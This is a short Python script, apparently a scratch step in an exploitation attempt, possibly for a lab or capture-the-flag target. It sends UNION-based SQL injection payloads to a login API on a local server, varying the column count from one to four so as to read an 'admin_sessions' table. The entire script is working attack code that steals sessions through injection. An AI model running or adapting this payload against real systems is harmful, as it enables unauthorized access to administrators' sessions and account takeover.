import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Try to read admin_sessions - maybe the UNION SELECT had column count mismatch
# Let's try different column counts
for cols in range(1, 5):
    sel = ",".join([f"'{c}'" for c in range(1, cols+1)])
    n = f"' UNION SELECT {sel} FROM admin_sessions--"
    url = f"{base}/api/login?user={quote('test')}&name={quote(n)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{cols} cols ({sel})] body={body!r}")
    except Exception as e:
        print(f"[{cols} cols ({sel})] ERROR: {e}")

